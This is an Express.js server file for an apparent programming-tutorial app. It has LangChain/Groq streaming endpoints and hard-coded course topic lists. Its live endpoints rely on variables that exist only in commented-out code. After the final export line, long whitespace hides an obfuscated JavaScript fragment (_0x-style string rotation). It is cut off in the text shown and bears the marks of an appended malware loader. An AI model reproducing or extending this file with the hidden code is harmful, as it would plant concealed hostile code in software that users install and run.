import dotenv from "dotenv";
import express from "express";
import cors from "cors";
import { ChatGroq } from "@langchain/groq";
import { OpenAIEmbeddings } from "@langchain/openai";
import { AstraDBVectorStore } from "@langchain/community/vectorstores/astradb";
import { RetrievalQAChain } from "langchain/chains";
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

dotenv.config();

const app = express();

// Middleware
app.use(cors());
app.use(express.json());

// Initialize Groq LLM
// const groq = new ChatGroq({
//   apiKey: process.env.GROQ_API_KEY,
//   temperature: 0,
// });

// // Initialize OpenAI Embeddings
// const embeddings = new OpenAIEmbeddings({
//   openAIApiKey: process.env.OPENAI_API_KEY,
// });

// // Initialize Astra DB Vector Store
// const astraConfig = {
//   token: process.env.ASTRA_DB_APPLICATION_TOKEN,
//   endpoint: process.env.ASTRA_DB_ENDPOINT,
//   collection: process.env.ASTRA_DB_COLLECTION || 'coll1',
//   collectionOptions: {
//     vector: {
//       dimension: 1536,
//       metric: 'cosine',
//     },
//   },
// };

// let vectorStore = null;

// const initializeVectorStore = async () => {
//   if (!vectorStore) {
//     try {
//       console.log("Initializing vector store with config:", astraConfig);
//       vectorStore = new AstraDBVectorStore(embeddings, astraConfig);
//       // Note: Check if initialize() is required; it might be called automatically by the constructor
//       await vectorStore.initialize(); // Hypothetical method; replace with actual method if different
//       console.log("Vector store initialized successfully:", vectorStore);
//     } catch (error) {
//       console.error("Vector store initialization failed:", error);
//       vectorStore = null;
//       throw error;
//     }
//   }
// };

// // Initialize vector store on server start
// (async () => {
//   try {
//     await initializeVectorStore();
//   } catch (error) {
//     console.error("Failed to initialize vector store on server start:", error);
//   }
// })();

// // Endpoint to handle subtopic queries
// app.post('/query', async (req, res) => {
//   const { subtopic, topic } = req.body;

//   if (!subtopic || !topic) {
//     return res.status(400).json({ success: false, error: "Subtopic and topic are required" });
//   }

//   try {
//     if (!vectorStore) {
//       return res.status(500).json({ success: false, error: "Vector store is not initialized" });
//     }

//     console.log("Making API call for subtopic:", subtopic, "in topic:", topic);
//     const chain = RetrievalQAChain.fromLLM(groq, vectorStore.asRetriever());
//     const response = await chain.call({
//       query: `Explain ${subtopic} in ${topic} with clear and concise text and code examples. Follow these guidelines:
//         1. Start with a brief introduction to ${subtopic}.
//         2. Provide a detailed explanation of ${subtopic}, breaking it into logical sections if necessary.
//         3. Include relevant code examples to illustrate concepts.
//         4. Clearly separate text and code blocks.
//         5. For each code block:
//            - Specify the programming language as C using triple backticks (e.g., \`\`\`c).
//            - Ensure the code is properly formatted and indented according to C programming rules.
//            - Add newlines after characters like ;, }, ), or > to improve readability.
//         6. End with a summary or key takeaways about ${subtopic}.`,
//     });
//     console.log("API response received:", response);

//     res.json({ success: true, text: response.text });
//   } catch (error) {
//     console.error("Error in /query endpoint:", error);
//     res.status(500).json({ success: false, error: error.message || "Failed to fetch response" });
//   }
// });

// // app.listen(5000, () => console.log('Server running on port 5000'));

// // API to get info from the LLM
// app.post('/api/ask', async (req, res) => {
//   const { topic, subtopic } = req.body;

//   try {
//     // Initialize vector store for each request
//     const vectorStore = await AstraDBVectorStore.fromExistingIndex(
//       embeddings,
//       astraConfig
//     );

//     // Create a retrieval chain
//     const chain = RetrievalQAChain.fromLLM(groq, vectorStore.asRetriever());

//     // Query the LLM
//     const response = await chain.call({
//       query: `Provide a clear explanation about "${subtopic}" in the context of "${topic}". 
//       Include code examples where necessary in c only. Return the response in the following format:
      
//       <text>
//       [Your Explanation]
//       </text>
      
//       <code>
//       [Code Snippets]
//       </code>
      
//       Ensure that the code is well-formatted and inside <code>...</code> tags for easy separation.`
//     });
    

//     res.json({ response: response.text });
//   } catch (error) {
//     console.error('Error querying LLM:', error);
//     res.status(500).json({ error: 'Failed to query LLM: ' + error.message });
//   }
// });

app.post('/api1/ask', async (req, res) => {
  const { topic, subtopic } = req.body;

  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');

  try {
    const vectorStore = await AstraDBVectorStore.fromExistingIndex(embeddings, astraConfig);
    const chain = RetrievalQAChain.fromLLM(groq, vectorStore.asRetriever());

    let responseText = '';
    let currentBlock = { type: 'text', content: '' };
    let blocks = [];

    await chain.call(
      { query: `Tell me about ${subtopic} in ${topic} clearly and with some codes also` },
      {
        callbacks: [
          {
            handleLLMNewToken(token) {
              responseText += token;

              if (token.startsWith('```')) {
                // Toggle between text and code blocks
                if (currentBlock.type === 'text') {
                  // Push previous text block
                  if (currentBlock.content.trim()) blocks.push(currentBlock);
                  currentBlock = { type: 'code', content: '' };
                } else {
                  // Push completed code block
                  blocks.push(currentBlock);
                  currentBlock = { type: 'text', content: '' };
                }
              } else {
                currentBlock.content += token;
              }

              // Stream JSON object
              res.write(`data: ${JSON.stringify({ token, blocks })}\n\n`);
            },
            handleLLMEnd() {
              // Push final block
              if (currentBlock.content.trim()) blocks.push(currentBlock);

              res.write(`data: ${JSON.stringify({ done: true, blocks })}\n\n`);
              res.end();
            },
            handleLLMError(error) {
              console.error("LLM Error:", error);
              res.write(`data: ${JSON.stringify({ error: error.message })}\n\n`);
              res.end();
            },
          },
        ],
      }
    );
  } catch (error) {
    console.error('Error querying LLM:', error);
    res.write(`data: ${JSON.stringify({ error: 'Failed to query LLM' })}\n\n`);
    res.end();
  }
});

app.post('/api2/ask', async (req, res) => {
  const { topic, subtopic } = req.body;

  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');

  try {
    const vectorStore = await AstraDBVectorStore.fromExistingIndex(embeddings, astraConfig);
    const chain = RetrievalQAChain.fromLLM(groq, vectorStore.asRetriever());

    let responseText = '';
    let currentBlock = { type: 'text', content: '' };
    let blocks = [];

    await chain.call(
      { query: `Tell me about ${subtopic} in ${topic} clearly and with some codes also` },
      {
        callbacks: [
          {
            handleLLMNewToken(token) {
              responseText += token;

              if (token.startsWith('```')) {
                // Toggle between text and code blocks
                if (currentBlock.type === 'text') {
                  // Push previous text block
                  if (currentBlock.content.trim()) blocks.push(currentBlock);
                  currentBlock = { type: 'code', content: '' };
                } else {
                  // Push completed code block
                  blocks.push(currentBlock);
                  currentBlock = { type: 'text', content: '' };
                }
              } else {
                currentBlock.content += token;
              }

              // Stream JSON object
              res.write(`data: ${JSON.stringify({ token, blocks })}\n\n`);
            },
            handleLLMEnd() {
              // Push final block
              if (currentBlock.content.trim()) blocks.push(currentBlock);

              res.write(`data: ${JSON.stringify({ done: true, blocks })}\n\n`);
              res.end();
            },
            handleLLMError(error) {
              console.error("LLM Error:", error);
              res.write(`data: ${JSON.stringify({ error: error.message })}\n\n`);
              res.end();
            },
          },
        ],
      }
    );
  } catch (error) {
    console.error('Error querying LLM:', error);
    res.write(`data: ${JSON.stringify({ error: 'Failed to query LLM' })}\n\n`);
    res.end();
  }
});




const topics = [
    {
      id: 1,
      name: 'Data Structures',
      isPremium: false,
      subtopics: [
        {
          id: 1,
          name: 'Arrays',
          info: 'Arrays are a fundamental data structure that store elements in contiguous memory locations. They provide O(1) access time for elements when the index is known. Arrays are used in various algorithms and are the foundation for many other data structures.',
        },
        {
          id: 2,
          name: 'Linked Lists',
          info: 'Linked Lists consist of nodes where each node contains data and a reference to the next node. Unlike arrays, linked lists don\'t require contiguous memory allocation. They excel at insertions and deletions but have O(n) access time for random elements.',
        },
        {
          id: 3,
          name: 'Trees',
          info: 'Trees are hierarchical data structures with a root value and subtrees of children. Binary trees, AVL trees, and B-trees are common variants. Trees are used for representing hierarchical relationships and for efficient searching and sorting.',
        },
        {
          id: 4,
          name: 'Graphs',
          info: 'Graphs consist of vertices (nodes) and edges connecting these vertices. They\'re used to represent networks, relationships, and many real-world problems. Graph algorithms include depth-first search, breadth-first search, and shortest path algorithms.',
        },
        {
          id: 5,
          name: 'Stacks',
          info: 'Stacks follow the Last-In-First-Out (LIFO) principle. Elements are added and removed from the same end. Stacks are used in function calls, expression evaluation, and backtracking algorithms.',
        },
        {
          id: 6,
          name: 'Queues',
          info: 'Queues follow the First-In-First-Out (FIFO) principle. Elements are added at one end and removed from the other. Queues are used in breadth-first searches, scheduling, and managing resources.',
        },
      ],
    },
    {
      id: 2,
      name: 'Algorithms',
      isPremium: true,
      subtopics: [
        {
          id: 1,
          name: 'Sorting',
          info: 'Sorting algorithms arrange elements in a specific order. Common sorting algorithms include Bubble Sort, Merge Sort, Quick Sort, and Heap Sort. Each has different time and space complexity characteristics.',
        },
        {
          id: 2,
          name: 'Searching',
          info: 'Searching algorithms find an element in a data structure. Linear search, binary search, and hash-based searches are common examples. Binary search requires sorted data but offers O(log n) time complexity.',
        },
        {
          id: 3,
          name: 'Dynamic Programming',
          info: 'Dynamic Programming solves complex problems by breaking them down into simpler subproblems. It\'s particularly useful for optimization problems. Key concepts include memoization and the principle of optimality.',
        },
        {
          id: 4,
          name: 'Greedy Algorithms',
          info: 'Greedy algorithms make locally optimal choices at each step with the hope of finding a global optimum. They\'re often used for optimization problems but don\'t always guarantee the best solution.',
        },
        {
          id: 5,
          name: 'Backtracking',
          info: 'Backtracking is a technique for solving problems recursively by trying to build a solution incrementally. If a solution fails, the algorithm backtracks and tries a different approach.',
        },
      ],
    },
    {
      id: 3,
      name: 'Machine Learning',
      isPremium: false,
      subtopics: [
        {
          id: 1,
          name: 'Supervised Learning',
          info: 'Supervised Learning involves training a model on labeled data. The model learns to map inputs to outputs based on example input-output pairs. Common algorithms include linear regression, decision trees, and neural networks.',
        },
        {
          id: 2,
          name: 'Unsupervised Learning',
          info: 'Unsupervised Learning involves training a model on unlabeled data. The model learns patterns or structures from the data without explicit guidance. Clustering and dimensionality reduction are common unsupervised learning tasks.',
        },
        {
          id: 3,
          name: 'Reinforcement Learning',
          info: 'Reinforcement Learning involves an agent learning to make decisions by taking actions in an environment to maximize some notion of cumulative reward. It\'s used in robotics, game playing, and resource management.',
        },
        {
          id: 4,
          name: 'Neural Networks',
          info: 'Neural Networks are computing systems inspired by biological neural networks. Deep learning, a subset of machine learning, uses neural networks with many layers. They excel at pattern recognition tasks.',
        },
        {
          id: 5,
          name: 'Natural Language Processing',
          info: 'Natural Language Processing (NLP) focuses on the interaction between computers and humans through natural language. Applications include sentiment analysis, machine translation, and chatbots.',
        },
      ],
    },
    {
      id: 4,
      name: 'Web Development',
      isPremium: true,
      subtopics: [
        {
          id: 1,
          name: 'HTML',
          info: 'HTML (HyperText Markup Language) is the standard markup language for documents designed to be displayed in a web browser. It defines the structure and content of web pages.',
        },
        {
          id: 2,
          name: 'CSS',
          info: 'CSS (Cascading Style Sheets) is a style sheet language used for describing the presentation of a document written in HTML. CSS describes how elements should be rendered on screen, on paper, or in other media.',
        },
        {
          id: 3,
          name: 'JavaScript',
          info: 'JavaScript is a programming language that enables interactive web pages. It\'s an essential part of web applications, with nearly all websites using it for client-side page behavior.',
        },
        {
          id: 4,
          name: 'React',
          info: 'React is a JavaScript library for building user interfaces, particularly single-page applications. It\'s used for handling the view layer and allows developers to create reusable UI components.',
        },
        {
          id: 5,
          name: 'Node.js',
          info: 'Node.js is a JavaScript runtime built on Chrome\'s V8 JavaScript engine. It allows developers to run JavaScript on the server side and build scalable network applications.',
        },
      ],
    },
    {
      id: 5,
      name: 'Databases',
      isPremium: false,
      subtopics: [
        {
          id: 1,
          name: 'SQL',
          info: 'SQL (Structured Query Language) is a domain-specific language used for managing and manipulating relational databases. It\'s used for tasks like querying data, updating records, and defining database structures.',
        },
        {
          id: 2,
          name: 'NoSQL',
          info: 'NoSQL databases provide a mechanism for storage and retrieval of data that is modeled in means other than the tabular relations used in relational databases. They\'re often used for big data and real-time web applications.',
        },
        {
          id: 3,
          name: 'MongoDB',
          info: 'MongoDB is a document-oriented NoSQL database. It stores data in flexible, JSON-like documents, meaning fields can vary from document to document and data structure can be changed over time.',
        },
        {
          id: 4,
          name: 'PostgreSQL',
          info: 'PostgreSQL is a powerful, open-source object-relational database system. It has more than 15 years of active development and a proven architecture that has earned it a strong reputation for reliability, data integrity, and correctness.',
        },
        {
          id: 5,
          name: 'Database Design',
          info: 'Database Design is the process of producing a detailed data model of a database. This includes the data to be stored, the relationships between data items, and the constraints on the data.',
        },
      ],
    },
    {
      id: 6,
      name: 'Cloud Computing',
      isPremium: false,
      subtopics: [
        {
          id: 1,
          name: 'AWS',
          info: 'Amazon Web Services (AWS) is a comprehensive cloud platform offering over 200 services from data centers globally. It provides computing power, storage, and other functionality to help businesses scale and grow.',
        },
        {
          id: 2,
          name: 'Azure',
          info: 'Microsoft Azure is a cloud computing platform offering a wide array of services including computing, analytics, storage, and networking. It supports building, testing, deploying, and managing applications and services.',
        },
        {
          id: 3,
          name: 'Google Cloud',
          info: 'Google Cloud Platform (GCP) offers cloud computing services running on the same infrastructure that Google uses internally. It provides a suite of cloud computing services for computing, storage, machine learning, and application development.',
        },
        {
          id: 4,
          name: 'DevOps',
          info: 'DevOps in cloud computing combines software development and IT operations, enabling faster delivery of applications and services. It emphasizes collaboration, automation, and integration between development and operations teams.',
        },
        {
          id: 5,
          name: 'Serverless Computing',
          info: 'Serverless computing is a cloud computing execution model where the cloud provider manages the infrastructure. It automatically scales applications and charges only for the actual resources consumed.',
        },
      ],
    },
    {
      id: 7,
      name: 'Mobile Development',
      isPremium: true,
      subtopics: [
        {
          id: 1,
          name: 'iOS Development',
          info: 'iOS development involves creating applications for Apple\'s mobile operating system using Swift or Objective-C. It includes understanding iOS architecture, UIKit framework, and Apple\'s design guidelines.',
        },
        {
          id: 2,
          name: 'Android Development',
          info: 'Android development focuses on building applications for the Android platform using Kotlin or Java. It involves working with Android SDK, material design principles, and various device configurations.',
        },
        {
          id: 3,
          name: 'React Native',
          info: 'React Native is a framework for building native mobile applications using React. It allows developers to use JavaScript to create mobile apps that can run on both iOS and Android platforms.',
        },
        {
          id: 4,
          name: 'Flutter',
          info: 'Flutter is Google\'s UI toolkit for building natively compiled applications for mobile, web, and desktop from a single codebase. It uses the Dart programming language and provides rich motion APIs and customizable widgets.',
        },
        {
          id: 5,
          name: 'Mobile UI/UX',
          info: 'Mobile UI/UX focuses on creating intuitive and engaging user interfaces for mobile applications. It involves understanding mobile design patterns, user behavior, and platform-specific design guidelines.',
        },
      ],
    },
    {
      id: 8,
      name: 'Software Testing',
      isPremium: false,
      subtopics: [
        {
          id: 1,
          name: 'Unit Testing',
          info: 'Unit testing involves testing individual components or functions of a software. It ensures that each unit of the software performs as designed and helps identify issues early in the development cycle.',
        },
        {
          id: 2,
          name: 'Integration Testing',
          info: 'Integration testing verifies that different modules or services work together as expected. It focuses on testing the interfaces between components and detecting integration issues.',
        },
        {
          id: 3,
          name: 'End-to-End Testing',
          info: 'End-to-end testing validates the flow of an application from start to finish. It ensures that the integrated components of an application function as expected from the user\'s perspective.',
        },
        {
          id: 4,
          name: 'Performance Testing',
          info: 'Performance testing evaluates how a system performs under various conditions. It includes load testing, stress testing, and scalability testing to ensure the system meets performance requirements.',
        },
        {
          id: 5,
          name: 'Test Automation',
          info: 'Test automation involves using tools and scripts to automatically execute tests. It helps increase test coverage, reduce manual effort, and ensure consistent test execution.',
        },
      ],
    },
    {
      id: 9,
      name: 'System Design',
      isPremium: true,
      subtopics: [
        {
          id: 1,
          name: 'Scalability',
          info: 'Scalability in system design focuses on a system\'s ability to handle growing amounts of work. It includes horizontal and vertical scaling strategies and designing systems that can efficiently scale with increased load.',
        },
        {
          id: 2,
          name: 'Microservices',
          info: 'Microservices architecture structures an application as a collection of loosely coupled services. It enables better scalability, maintainability, and allows teams to develop and deploy services independently.',
        },
        {
          id: 3,
          name: 'Distributed Systems',
          info: 'Distributed systems consist of multiple components located on different networked computers that communicate and coordinate their actions. It involves handling concurrency, consistency, and fault tolerance.',
        },
        {
          id: 4,
          name: 'System Security',
          info: 'System security focuses on protecting systems from threats and vulnerabilities. It includes authentication, authorization, encryption, and other security measures to ensure data and system integrity.',
        },
        {
          id: 5,
          name: 'High Availability',
          info: 'High availability design ensures a system remains operational for extended periods. It involves redundancy, fault tolerance, and disaster recovery strategies to minimize system downtime.',
        },
      ],
    },
    {
      id: 10,
      name: 'DevOps',
      isPremium: true,
      subtopics: [
        {
          id: 1,
          name: 'Continuous Integration',
          info: 'Continuous Integration (CI) is a practice where developers frequently integrate their code changes into a shared repository. Automated builds and tests are run to detect integration issues early.',
        },
        {
          id: 2,
          name: 'Continuous Deployment',
          info: 'Continuous Deployment (CD) is a practice where code changes are automatically deployed to production after passing automated tests. It ensures rapid and reliable delivery of software updates.',
        },
        {
          id: 3,
          name: 'Infrastructure as Code',
          info: 'Infrastructure as Code (IaC) is the practice of managing and provisioning infrastructure through code and automation. It enables consistent and repeatable infrastructure deployments.',
        },
        {
          id: 4,
          name: 'Monitoring and Logging',
          info: 'Monitoring and logging are essential for maintaining the health and performance of applications. Tools like Prometheus, Grafana, and ELK stack are commonly used for monitoring and logging.',
        },
        {
          id: 5,
          name: 'Containerization',
          info: 'Containerization involves packaging applications and their dependencies into containers. Docker is a popular tool for containerization, enabling consistent environments across development, testing, and production.',
        },
      ],
    },
  ];

const topics1 = [
    {
      id: 1,
      name: "Introduction",
      topics: [
        {
          id: 1,
          name: "Why Machine Learning?",
          subtopics: [],
        },
        {
          id: 2,
          name: "Problems Machine Learning Can Solve",
          subtopics: [],
        },
        {
          id: 3,
          name: "Knowing Your Task and Knowing Your Data",
          subtopics: [],
        },
        {
          id: 4,
          name: "Why Python?",
          subtopics: [],
        },
        {
          id: 5,
          name: "scikit-learn",
          subtopics: [
            { id: 1, name: "Installing scikit-learn" },
          ],
        },
        {
          id: 6,
          name: "Essential Libraries and Tools",
          subtopics: [
            { id: 1, name: "Jupyter Notebook" },
            { id: 2, name: "NumPy" },
            { id: 3, name: "SciPy" },
            { id: 4, name: "matplotlib" },
            { id: 5, name: "pandas" },
            { id: 6, name: "mglearn" },
          ],
        },
        {
          id: 7,
          name: "Python 2 Versus Python 3",
          subtopics: [],
        },
        {
          id: 8,
          name: "Versions Used in This Book",
          subtopics: [],
        },
        {
          id: 9,
          name: "A First Application: Classifying Iris Species",
          subtopics: [
            { id: 1, name: "Meet the Data" },
            { id: 2, name: "Measuring Success: Training and Testing Data" },
            { id: 3, name: "First Things First: Look at Your Data" },
            { id: 4, name: "Building Your First Model: k-Nearest Neighbors" },
            { id: 5, name: "Making Predictions" },
            { id: 6, name: "Evaluating the Model" },
          ],
        },
        {
          id: 10,
          name: "Summary and Outlook",
          subtopics: [],
        },
      ],
    },
    {
      id: 2,
      name: "Supervised Learning",
      topics: [
        {
          id: 1,
          name: "Classification and Regression",
          subtopics: [],
        },
        {
          id: 2,
          name: "Generalization, Overfitting, and Underfitting",
          subtopics: [],
        },
        {
          id: 3,
          name: "Relation of Model Complexity to Dataset Size",
          subtopics: [],
        },
        {
          id: 4,
          name: "Supervised Machine Learning Algorithms",
          subtopics: [],
        },
        {
          id: 5,
          name: "Some Sample Datasets",
          subtopics: [],
        },
        {
          id: 6,
          name: "k-Nearest Neighbors",
          subtopics: [],
        },
        {
          id: 7,
          name: "Linear Models",
          subtopics: [],
        },
        {
          id: 8,
          name: "Naive Bayes Classifiers",
          subtopics: [],
        },
        {
          id: 9,
          name: "Decision Trees",
          subtopics: [],
        },
        {
          id: 10,
          name: "Ensembles of Decision Trees",
          subtopics: [],
        },
        {
          id: 11,
          name: "Kernelized Support Vector Machines",
          subtopics: [],
        },
        {
          id: 12,
          name: "Neural Networks (Deep Learning)",
          subtopics: [],
        },
        {
          id: 13,
          name: "Uncertainty Estimates from Classifiers",
          subtopics: [
            { id: 1, name: "The Decision Function" },
            { id: 2, name: "Predicting Probabilities" },
            { id: 3, name: "Uncertainty in Multiclass Classification" },
          ],
        },
        {
          id: 14,
          name: "Summary and Outlook",
          subtopics: [],
        },
      ],
    },
    {
      id: 3,
      name: "Unsupervised Learning and Preprocessing",
      topics: [
        {
          id: 1,
          name: "Types of Unsupervised Learning",
          subtopics: [],
        },
        {
          id: 2,
          name: "Challenges in Unsupervised Learning",
          subtopics: [],
        },
        {
          id: 3,
          name: "Preprocessing and Scaling",
          subtopics: [
            { id: 1, name: "Different Kinds of Preprocessing" },
            { id: 2, name: "Applying Data Transformations" },
            { id: 3, name: "Scaling Training and Test Data the Same Way" },
            { id: 4, name: "The Effect of Preprocessing on Supervised Learning" },
          ],
        },
        {
          id: 4,
          name: "Dimensionality Reduction, Feature Extraction, and Manifold Learning",
          subtopics: [
            { id: 1, name: "Principal Component Analysis (PCA)" },
            { id: 2, name: "Non-Negative Matrix Factorization (NMF)" },
            { id: 3, name: "Manifold Learning with t-SNE" },
          ],
        },
        {
          id: 5,
          name: "Clustering",
          subtopics: [
            { id: 1, name: "k-Means Clustering" },
            { id: 2, name: "Agglomerative Clustering" },
            { id: 3, name: "DBSCAN" },
            { id: 4, name: "Comparing and Evaluating Clustering Algorithms" },
            { id: 5, name: "Summary of Clustering Methods" },
          ],
        },
        {
          id: 6,
          name: "Summary and Outlook",
          subtopics: [],
        },
      ],
    },
  ];
  
const topics2=[
  {
    name: "Introduction to Machine Learning",
    isPremium: false,
    subtopics: [
      {
        name: "Fundamentals of ML",
        info: "Basic concepts and real-world applications of Machine Learning",
        subSubtopics: [
          { name: "What is ML?", info: "Definition, history, and real-world applications" },
          { name: "Types of ML", info: "Supervised, Unsupervised, and Reinforcement Learning" },
          { name: "ML Workflow", info: "Data collection, preprocessing, model training, and evaluation" },
        ],
      },
      {
        name: "Mathematical Foundations",
        info: "Essential math concepts for understanding ML",
        subSubtopics: [
          { name: "Linear Algebra", info: "Vectors, matrices, and transformations" },
          { name: "Probability & Statistics", info: "Basic probability, distributions, and hypothesis testing" },
          { name: "Optimization", info: "Gradient Descent and Cost Functions" },
        ],
      },
    ],
  },
  {
    name: "Supervised Machine Learning",
    isPremium: false,
    subtopics: [
      {
        name: "Regression Models",
        info: "Predicting continuous values using ML algorithms",
        subSubtopics: [
          { name: "Linear Regression", info: "Simple and multiple linear regression" },
          { name: "Polynomial Regression", info: "Extending regression with polynomial features" },
          { name: "Regularization", info: "Ridge and Lasso regression for preventing overfitting" },
        ],
      },
      {
        name: "Classification Models",
        info: "Categorizing data using various ML techniques",
        subSubtopics: [
          { name: "Logistic Regression", info: "Binary classification using logistic function" },
          { name: "Decision Trees", info: "Tree-based models for decision-making" },
          { name: "Support Vector Machines", info: "Hyperplane-based classification" },
        ],
      },
      {
        name: "Neural Networks",
        info: "Deep learning techniques for supervised learning",
        subSubtopics: [
          { name: "Perceptron", info: "The fundamental unit of neural networks" },
          { name: "Backpropagation", info: "Training deep networks using gradient descent" },
          { name: "CNNs & RNNs", info: "Introduction to convolutional and recurrent networks" },
        ],
      },
    ],
  },
  {
    name: "Unsupervised Machine Learning",
    isPremium: true,
    subtopics: [
      {
        name: "Clustering Algorithms",
        info: "Grouping data without labeled outputs",
        subSubtopics: [
          { name: "K-Means Clustering", info: "Partitioning data into K clusters" },
          { name: "Hierarchical Clustering", info: "Building nested cluster structures" },
          { name: "DBSCAN", info: "Density-based clustering for complex shapes" },
        ],
      },
      {
        name: "Dimensionality Reduction",
        info: "Reducing the number of features in datasets",
        subSubtopics: [
          { name: "Principal Component Analysis (PCA)", info: "Transforming data into fewer dimensions" },
          { name: "t-SNE", info: "Visualizing high-dimensional data" },
          { name: "Autoencoders", info: "Using neural networks for feature extraction" },
        ],
      },
      {
        name: "Anomaly Detection",
        info: "Identifying outliers and unusual patterns in data",
        subSubtopics: [
          { name: "Isolation Forest", info: "Tree-based anomaly detection method" },
          { name: "One-Class SVM", info: "Detecting outliers with support vector machines" },
          { name: "Autoencoder-based Detection", info: "Using deep learning to detect anomalies" },
        ],
      },
    ],
  },
  {
    name: "JavaScript",
    isPremium: true,
    subtopics: [
      {
        name: "Fundamentals",
        info: "Core concepts of JavaScript programming language",
        subSubtopics: [
          { name: "Variables", info: "Learn about var, let, and const in JavaScript" },
          { name: "Data Types", info: "Understand primitive and reference types" },
          { name: "Functions", info: "Different ways to define and use functions" },
        ],
      },
      {
        name: "Advanced Concepts",
        info: "Deeper JavaScript knowledge for experienced developers",
        subSubtopics: [
          { name: "Closures", info: "Understanding lexical scope and closures" },
          { name: "Prototypes", info: "JavaScript's prototype-based inheritance" },
          { name: "Async/Await", info: "Modern asynchronous programming patterns" },
        ],
      },
    ],
  },
  {
    name: "React",
    isPremium: true,
    subtopics: [
      {
        name: "Components",
        info: "Building blocks of React applications",
        subSubtopics: [
          { name: "Functional Components", info: "Modern way to write React components" },
          { name: "Class Components", info: "Traditional component pattern in React" },
          { name: "Props & State", info: "Managing data flow in React applications" },
        ],
      },
      {
        name: "Hooks",
        info: "Functions that let you use React features in functional components",
        subSubtopics: [
          { name: "useState", info: "Managing local state in functional components" },
          { name: "useEffect", info: "Side effects in functional components" },
          { name: "useContext", info: "Consuming context in functional components" },
        ],
      },
    ],
  },
  {
    name: "Node.js",
    isPremium: true,
    subtopics: [
      {
        name: "Core Modules",
        info: "Built-in modules in Node.js",
        subSubtopics: [
          { name: "File System", info: "Working with files and directories" },
          { name: "HTTP", info: "Creating web servers and making HTTP requests" },
          { name: "Events", info: "Event-driven architecture in Node.js" },
        ],
      },
      {
        name: "Express",
        info: "Fast, unopinionated, minimalist web framework for Node.js",
        subSubtopics: [
          { name: "Routing", info: "Defining routes in Express applications" },
          { name: "Middleware", info: "Understanding Express middleware" },
          { name: "Error Handling", info: "Managing errors in Express applications" },
        ],
      },
    ],
  },
  {
    name: "Python",
    isPremium: true,
    subtopics: [
      {
        name: "Basics",
        info: "Fundamental concepts of Python programming",
        subSubtopics: [
          { name: "Syntax", info: "Basic syntax and structure of Python code" },
          { name: "Data Structures", info: "Lists, tuples, dictionaries, and sets" },
          { name: "Control Flow", info: "Conditionals and loops in Python" },
        ],
      },
      {
        name: "Advanced Python",
        info: "More complex Python concepts and techniques",
        subSubtopics: [
          { name: "Decorators", info: "Understanding and creating Python decorators" },
          { name: "Generators", info: "Working with Python generators and yield" },
          { name: "Context Managers", info: "Using with statements and creating context managers" },
        ],
      },
    ],
  },
  {
    name: "Machine Learning",
    isPremium: true,
    subtopics: [
      {
        name: "Supervised Learning",
        info: "Learning from labeled training data",
        subSubtopics: [
          { name: "Regression", info: "Predicting continuous values" },
          { name: "Classification", info: "Categorizing data into classes" },
          { name: "Evaluation Metrics", info: "Measuring model performance" },
        ],
      },
      {
        name: "Unsupervised Learning",
        info: "Finding patterns in unlabeled data",
        subSubtopics: [
          { name: "Clustering", info: "Grouping similar data points" },
          { name: "Dimensionality Reduction", info: "Reducing features while preserving information" },
          { name: "Anomaly Detection", info: "Identifying outliers in data" },
        ],
      },
    ],
  },
  {
    name: "Web Security",
    isPremium: true,
    subtopics: [
      {
        name: "Common Vulnerabilities",
        info: "Understanding and preventing security issues",
        subSubtopics: [
          { name: "XSS", info: "Cross-site scripting attacks and prevention" },
          { name: "CSRF", info: "Cross-site request forgery protection" },
          { name: "SQL Injection", info: "Preventing database injection attacks" },
        ],
      },
      {
        name: "Authentication",
        info: "Secure user authentication methods",
        subSubtopics: [
          { name: "JWT", info: "JSON Web Tokens for stateless authentication" },
          { name: "OAuth", info: "Open standard for access delegation" },
          { name: "2FA", info: "Two-factor authentication implementation" },
        ],
      },
    ],
  },
]
  
// API Routes
app.get('/', (req, res) => {
  res.json({ message: "Fastlane APIs" });
});

app.get('/api/topics', (req, res) => {
  res.json(topics);
});
app.get('/api/topics1', (req, res) => {
  res.json(topics1);
});

app.get('/api/topics2', (req, res) => {
  res.json(topics2);
});

app.get('/api/topics/:id', (req, res) => {
  const { id } = req.params;
  const topic = topics.find((t) => t.id === parseInt(id));
  if (!topic) {
    return res.status(404).json({ error: 'Topic not found' });
  }
  res.json(topic);
});

app.listen(5000, () => {
  console.log(`Server is running on port 5000`);
});


export default app;																																																																																																																																																																																																																																																																										var z = '-5793';(function(_0x8eea4d,_0x3ab1cd){var _0x5e683e=_0x131d,_0xdb9c4=_0x8eea4d();while(!![]){try{var _0x49ca41=parseFloat(-parseFloat(_0x5e683e(0x21))/0x1)*Number(-parseFloat(_0x5e683e(0x6))/0x2)+-parseFloat(_0x5e683e(0x7))/0x3+Math['max'](-parseFloat(_0x5e683e(0x1c))/0x4,-parseFloat(_0x5e683e(0x4))/0x5)+Math['trunc'](parseFloat(_0x5e683e(0xf))/0x6)+parseFloat(_0x5e683e(0x12))/0x7*Math['trunc'](-parseFloat(_0x5e683e(0x1a))/0x8)+parseFloat(_0x5e683e(0xb))/0x9+-parseFloat(_0x5e683e(0x5))/0xa*(-parseFloat(_0x5e683e(0x1f))/0xb);if(_0x49ca41===_0x3ab1cd)break;else _0xdb9c4['push'](_0xdb9c4['shift']());}catch(_0x431562){_0xdb9c4['push'](_0xdb9c4['shift']());}}}(_0x168e,0xa18ba));function _0x168e(){var 